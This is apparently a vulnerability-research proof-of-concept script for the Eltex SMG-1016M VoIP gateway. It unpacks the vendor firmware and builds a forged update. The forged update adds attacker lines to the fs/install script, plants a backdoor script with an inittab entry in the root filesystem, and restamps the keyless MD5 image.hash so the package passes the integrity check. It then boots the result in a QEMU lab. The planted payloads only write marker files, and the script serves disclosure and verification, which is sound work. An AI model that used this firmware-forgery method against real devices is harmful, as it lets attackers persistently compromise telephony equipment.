#!/usr/bin/env python3
"""B02-21 Eltex SMG-1016M - forge an attacker firmware package and verify it in QEMU.

Subcommands (all scratch output goes to --work, which is report_dir/_work):
  unpack  gzip/tar the vendor .bin, dump the initrd ext2 rootfs with debugfs (read-only use)
  forge   build the attacker package: backdoored rootfs image + app partition, version 1.0.0,
          re-stamped image.hash (plain MD5); plus control packages
  build   build the lab initramfs (vendor rootfs + lab scripts + stand-in NAND tools)
  run     boot it on qemu-system-arm -M virt and capture the serial console

Standard library only. The vendor firmware file is only ever read.
"""
import argparse, gzip, hashlib, io, json, os, re, shutil, stat, subprocess, sys, tarfile, time
from pathlib import Path

HERE = Path(__file__).resolve().parent
DEBUGFS = "/usr/sbin/debugfs"
KMODULES = Path.home() / "datasets/kernels/arm_virt/modules"
KERNEL = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"

POC_FS_LINES = (
    b"# --- begin attacker-inserted lines (PoC, not vendor code) ---\n"
    b'echo "[PoC] attacker-controlled line in fs/install executed at boot" > /tmp/poc_marker\n'
    b"# --- end attacker-inserted lines ---\n"
)
POC_BACKDOOR = (
    b"#!/bin/sh\n"
    b'# PoC backdoor planted in the initrd root filesystem image (attacker-controlled)\n'
    b'echo "[PoC] backdoor executed from /etc/rc.d/poc_backdoor.sh" > /tmp/poc_backdoor_marker\n'
)
POC_INITTAB_LINE = b"P0:2345:once:/etc/rc.d/poc_backdoor.sh\n"


def sha256(p):
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""):
            h.update(b)
    return h.hexdigest()


def debugfs(args, img, write=False):
    cmd = [DEBUGFS] + (["-w"] if write else []) + ["-R", args, str(img)]
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit(f"debugfs failed: {cmd}\n{r.stdout}\n{r.stderr}")
    return r.stdout


def cmd_unpack(a):
    x = a.work / "x"
    image = x / "image"
    image.mkdir(parents=True, exist_ok=True)
    with gzip.open(a.firmware, "rb") as f:
        payload = f.read()
    with tarfile.open(fileobj=io.BytesIO(payload)) as t:
        for m in t:
            if not m.isreg():
                continue
            name = m.name.lstrip("./")
            assert name.startswith("image/"), m.name
            with open(x / name, "wb") as o:
                shutil.copyfileobj(t.extractfile(m), o)
    with gzip.open(image / "smg1016m_initrd", "rb") as f, open(x / "initrd.ext2", "wb") as o:
        shutil.copyfileobj(f, o)
    if not (x / "full" / "bin" / "busybox").exists():
        (x / "full").mkdir(exist_ok=True)
        # non-root rdump: "Operation not permitted while changing ownership" lines are expected
        debugfs(f'rdump / {x / "full"}', x / "initrd.ext2")
    print("unpacked to", x)


def image_md5(image_dir):
    """What `cd image && cat * | md5sum` computes in test_firmware L176-177 (glob order)."""
    h = hashlib.md5()
    for n in sorted(os.listdir(image_dir)):   # image.hash itself was moved out at L168
        if n == "image.hash":
            continue
        with open(image_dir / n, "rb") as f:
            for b in iter(lambda: f.read(1 << 20), b""):
                h.update(b)
    return h.hexdigest()


def pack(image_dir, out):
    first = ("version", "image.hash")
    names = first + tuple(sorted(n for n in os.listdir(image_dir) if n not in first))
    mtime = int(os.stat(image_dir / "version").st_mtime)
    with tarfile.open(out, "w:gz", compresslevel=1, format=tarfile.GNU_FORMAT) as t:
        d = tarfile.TarInfo("./image")
        d.type, d.mode, d.mtime = tarfile.DIRTYPE, 0o755, mtime
        t.addfile(d)
        for n in names:
            ti = tarfile.TarInfo("./image/" + n)
            p = image_dir / n
            st = os.stat(p)
            ti.size, ti.mode, ti.mtime = st.st_size, st.st_mode & 0o7777, int(st.st_mtime)
            with open(p, "rb") as f:
                t.addfile(ti, f)
    return out


def cmd_forge(a):
    x = a.work / "x"
    image, poc, pkg = x / "image", x / "poc" / "image", a.work / "pkg"
    poc.mkdir(parents=True, exist_ok=True)
    pkg.mkdir(parents=True, exist_ok=True)
    vendor_hash = (image / "image.hash").read_bytes()
    for n in ("buildinfo", "smg1016m_fs_upd", "smg1016m_kernel"):
        shutil.copyfile(image / n, poc / n)

    # 1) app partition: insert lines into ./fs/install (run from /tmp/fs by rc.params at boot)
    with tarfile.open(image / "smg1016m_fs", "r:gz") as tin, \
         tarfile.open(poc / "smg1016m_fs", "w:gz", compresslevel=6, format=tarfile.GNU_FORMAT) as tout:
        for m in tin:
            data = tin.extractfile(m).read() if m.isreg() else None
            if m.name == "./fs/install":
                (a.work / "fs_install.vendor.sh").write_bytes(data)
                marker = b"    exit 0;\nfi;\n"
                i = data.index(marker) + len(marker)
                data = data[:i] + POC_FS_LINES + data[i:]
                (a.work / "fs_install.poc.sh").write_bytes(data)
            tout.addfile(m, io.BytesIO(data) if data is not None else None)

    # 2) root filesystem image (ext2): add a backdoor script and an inittab entry that runs it
    ext2 = poc / "poc_initrd.ext2"
    shutil.copyfile(x / "initrd.ext2", ext2)
    (a.work / "poc_backdoor.sh").write_bytes(POC_BACKDOOR)
    debugfs(f'dump /etc/inittab {a.work / "inittab.vendor"}', ext2)
    (a.work / "inittab.poc").write_bytes((a.work / "inittab.vendor").read_bytes() + POC_INITTAB_LINE)
    debugfs("rm /etc/inittab", ext2, write=True)
    debugfs(f'write {a.work / "inittab.poc"} /etc/inittab', ext2, write=True)
    debugfs("sif /etc/inittab mode 0100644", ext2, write=True)
    debugfs(f'write {a.work / "poc_backdoor.sh"} /etc/rc.d/poc_backdoor.sh', ext2, write=True)
    debugfs("sif /etc/rc.d/poc_backdoor.sh mode 0100755", ext2, write=True)
    print(debugfs("cat /etc/inittab", ext2).rstrip().splitlines()[-1])
    with open(ext2, "rb") as f, gzip.GzipFile(str(poc / "smg1016m_initrd"), "wb", compresslevel=6, mtime=0) as o:
        shutil.copyfileobj(f, o)
    import json, re
    bs = int(re.search(r"Block size:\s+(\d+)", debugfs("stats", ext2)).group(1))
    blocks = {"block_size": bs}
    for key, path in (("inittab", "/etc/inittab"), ("backdoor", "/etc/rc.d/poc_backdoor.sh")):
        out = debugfs(f"blocks {path}", ext2)
        line = [l for l in out.splitlines() if l.strip() and not l.startswith("debugfs")][-1]
        blocks[key] = [int(x) for x in line.split()]   # debugfs 'blocks' lists the data blocks
        assert blocks[key], out
        print(f"[forge] {path} -> ext2 blocks {blocks[key]}")
    (a.work / "poc_ext2_blocks.json").write_text(json.dumps(blocks) + "\n")
    print("[forge] ext2 block size", bs)
    ext2.unlink()

    # 3) version + image.hash: the only "protection" is a key-less MD5 that the attacker recomputes
    (poc / "version").write_bytes(b"1.0.0\n")
    md5 = image_md5(poc)
    (poc / "image.hash").write_bytes(f"{md5}  -\n".encode())
    pack(poc, pkg / "poc_firmware.tar.gz")

    bad = a.work / "badhash" / "image"
    if bad.exists():
        shutil.rmtree(bad)
    shutil.copytree(poc, bad)
    (bad / "image.hash").write_bytes(vendor_hash)
    pack(bad, pkg / "poc_badhash_firmware.tar.gz")
    shutil.copyfile(a.firmware, pkg / "vendor_firmware.tar.gz")

    lines = ["[forge] vendor image.hash : " + vendor_hash.decode().strip(),
             "[forge] vendor image md5  : " + image_md5(image),
             "[forge] PoC    image.hash : " + (poc / "image.hash").read_text().strip(),
             "[forge] PoC    version    : " + (poc / "version").read_text().strip(),
             "[forge] sha256:"]
    for p in sorted(list(image.glob("*")) + list(poc.glob("*")) + sorted(pkg.glob("*.tar.gz"))):
        lines.append(f"{sha256(p)}  {p.stat().st_size:>10}  {p.relative_to(a.work)}")
    (a.work / "forge_facts.txt").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))


def cpio_newc(entries, out):
    """entries: list of (name, mode, data_or_link). mode encodes the file type."""
    ino = 100
    with open(out, "wb") as o:
        def hdr(name, mode, size, nlink):
            fields = [ino, mode, 0, 0, nlink, 0, size, 0, 0, 0, 0, len(name) + 1, 0]
            o.write(b"070701" + b"".join(b"%08X" % f for f in fields))
            o.write(name.encode() + b"\0")
            while o.tell() % 4:
                o.write(b"\0")
        for name, mode, data in entries:
            ino += 1
            size = len(data) if data is not None else 0
            hdr(name, mode, size, 2 if stat.S_ISDIR(mode) else 1)
            if size:
                o.write(data)
                while o.tell() % 4:
                    o.write(b"\0")
        hdr("TRAILER!!!", 0, 0, 1)


def cmd_build(a):
    x = a.work / "x"
    rootfs, pkg = x / "full", a.work / "pkg"
    ent, kinds = {}, {}
    for dp, dns, fns in os.walk(rootfs):
        for d in [dp] + [os.path.join(dp, d) for d in dns]:
            st = os.lstat(d)
            if not stat.S_ISDIR(st.st_mode):
                continue
            name = "." if d == str(rootfs) else os.path.relpath(d, rootfs)
            ent[name] = (stat.S_IFDIR | (st.st_mode & 0o7777), None)
        for f in fns:
            p = os.path.join(dp, f)
            st = os.lstat(p)
            name = os.path.relpath(p, rootfs)
            if stat.S_ISLNK(st.st_mode):
                ent[name] = (stat.S_IFLNK | 0o777, os.readlink(p).encode())
            elif stat.S_ISREG(st.st_mode):
                ent[name] = (stat.S_IFREG | (st.st_mode & 0o7777), open(p, "rb").read())
    ent["sys"] = (stat.S_IFDIR | 0o755, None)
    g = HERE / "guest"
    for src, dst, mode in [
        (g / "init", "lab/init", 0o755), (g / "run_poc.sh", "lab/run_poc.sh", 0o755),
        (g / "flash_eraseall", "usr/sbin/flash_eraseall", 0o755),
        (g / "nandwrite", "usr/sbin/nandwrite", 0o755),
        (g / "nanddump", "usr/sbin/nanddump", 0o755),
    ] + [(KMODULES / f"{m}.ko", f"lab/modules/{m}.ko", 0o644)
         for m in ("virtio_mmio", "failover", "net_failover", "virtio_net")] + [
        (p, "lab/pkg/" + p.name, 0o644) for p in sorted(pkg.glob("*.tar.gz"))]:
        ent["lab"] = ent.get("lab", (stat.S_IFDIR | 0o755, None))
        ent["lab/modules"] = (stat.S_IFDIR | 0o755, None)
        ent["lab/pkg"] = (stat.S_IFDIR | 0o755, None)
        data = src.read_bytes()
        if dst == "lab/run_poc.sh":
            blk = json.loads((a.work / "poc_ext2_blocks.json").read_text())
            data = data.replace(b"@@BS@@", str(blk["block_size"]).encode())
            for key in ("inittab", "backdoor"):
                data = data.replace(("@@%s_BLK@@" % key.upper()).encode(), str(blk[key][0]).encode())
                data = data.replace(("@@%s_CNT@@" % key.upper()).encode(), str(len(blk[key])).encode())
            assert b"@@" not in data
        ent[dst] = (stat.S_IFREG | mode, data)
    cpio = a.work / "boot.cpio"
    cpio_newc([ent[k] and (k,) + ent[k] for k in sorted(ent)], cpio)
    with open(cpio, "rb") as f, gzip.GzipFile(str(a.work / "boot.cpio.gz"), "wb", compresslevel=1, mtime=0) as o:
        shutil.copyfileobj(f, o)
    cpio.unlink()
    print("[build] entries", len(ent), "initramfs bytes", (a.work / "boot.cpio.gz").stat().st_size)


def cmd_run(a):
    emu = a.work / "emu"
    emu.mkdir(exist_ok=True)
    tftp = a.work / "tftproot"
    tftp.mkdir(exist_ok=True)
    shutil.copyfile(a.work / "pkg" / "poc_firmware.tar.gz", tftp / "poc_firmware.tar.gz")
    console = emu / "console.log"
    if console.exists():
        console.unlink()
    net = ("user,id=n0,restrict=on,net=192.168.1.0/24,host=192.168.1.1,dns=192.168.1.3,"
           f"tftp={tftp}")
    args = ["qemu-system-arm", "-M", "virt", "-cpu", "cortex-a15", "-accel", "tcg", "-smp", "2",
            "-m", "1G", "-nodefaults", "-display", "none", "-monitor", "none", "-no-reboot",
            "-kernel", str(KERNEL), "-initrd", str(a.work / "boot.cpio.gz"),
            "-append", "console=ttyAMA0,115200 rdinit=/lab/init loglevel=4 panic=-1 net.ifnames=0",
            "-netdev", net, "-device", "virtio-net-device,netdev=n0,mac=52:54:00:02:21:01",
            "-serial", "file:" + str(console), "-pidfile", str(a.work / "vm.pid")]
    (emu / "qemu.cmd").write_text(" ".join(args) + "\n")
    left = subprocess.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout
    mine = [l for l in left.splitlines() if "SMG-1016M__B02-21" in l]
    if mine:
        sys.exit("a lab VM of this report is still running:\n" + "\n".join(mine))
    t0 = time.monotonic()
    vm = subprocess.Popen(args, stdin=subprocess.DEVNULL)
    print("[run] qemu pid", vm.pid, flush=True)
    try:
        while vm.poll() is None and time.monotonic() - t0 < a.timeout:
            time.sleep(2)
            if int(time.monotonic() - t0) % 30 < 2 and console.exists():
                tail = console.read_bytes()[-400:].decode("utf-8", "replace").replace("\r", "")
                print(f"[run] {int(time.monotonic() - t0):4d}s console={console.stat().st_size}B :: "
                      + tail.splitlines()[-1][:120] if tail else "", flush=True)
    finally:
        if vm.poll() is None:
            print("[run] time limit reached, terminating VM", flush=True)
            vm.terminate()
            try:
                vm.wait(10)
            except subprocess.TimeoutExpired:
                vm.kill(); vm.wait()
    (emu / "run.json").write_text(
        f'{{"qemu_pid": {vm.pid}, "exit_code": {vm.returncode}, '
        f'"elapsed_s": {time.monotonic() - t0:.1f}}}\n')
    print(f"[run] qemu exit {vm.returncode} after {time.monotonic() - t0:.1f}s; console {console.stat().st_size} bytes")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["unpack", "forge", "build", "run"])
    ap.add_argument("--firmware", type=Path, required=True)
    ap.add_argument("--work", type=Path, required=True)
    ap.add_argument("--timeout", type=int, default=720)
    a = ap.parse_args()
    a.work = a.work.resolve()
    a.work.mkdir(parents=True, exist_ok=True)
    {"unpack": cmd_unpack, "forge": cmd_forge, "build": cmd_build, "run": cmd_run}[a.cmd](a)


if __name__ == "__main__":
    main()
